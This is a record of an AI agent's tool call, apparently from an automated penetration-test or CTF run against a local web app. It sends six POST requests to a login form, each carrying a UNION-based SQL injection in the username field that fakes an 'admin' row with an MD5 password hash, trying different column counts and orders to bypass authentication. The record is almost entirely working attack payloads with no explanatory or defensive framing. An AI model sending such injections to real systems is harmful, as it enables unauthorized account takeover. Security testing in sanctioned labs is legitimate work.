# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"u3_a","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 1,'admin',MD5('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3列 UNION (id,username,password)","tool_name":"do_http_request"},{"identifier":"u3_b","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 1,MD5('pass1234'),'admin' -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3列 UNION (id,password,username)","tool_name":"do_http_request"},{"identifier":"u3_c","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 'admin','x',MD5('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3列 UNION (username,x,password)","tool_name":"do_http_request"},{"identifier":"u3_d","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 1,2,MD5('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3列 UNION 纯值占位","tool_name":"do_http_request"},{"identifier":"u4_a","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 1,'admin','x',MD5('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"4列 UNION","tool_name":"do_http_request"},{"identifier":"u3_e","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5('pass1234'),'admin',1 -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3列 UNION (password,username,id)","tool_name":"do_http_request"}],"identifier":"multi_column_union_bypass"}
```

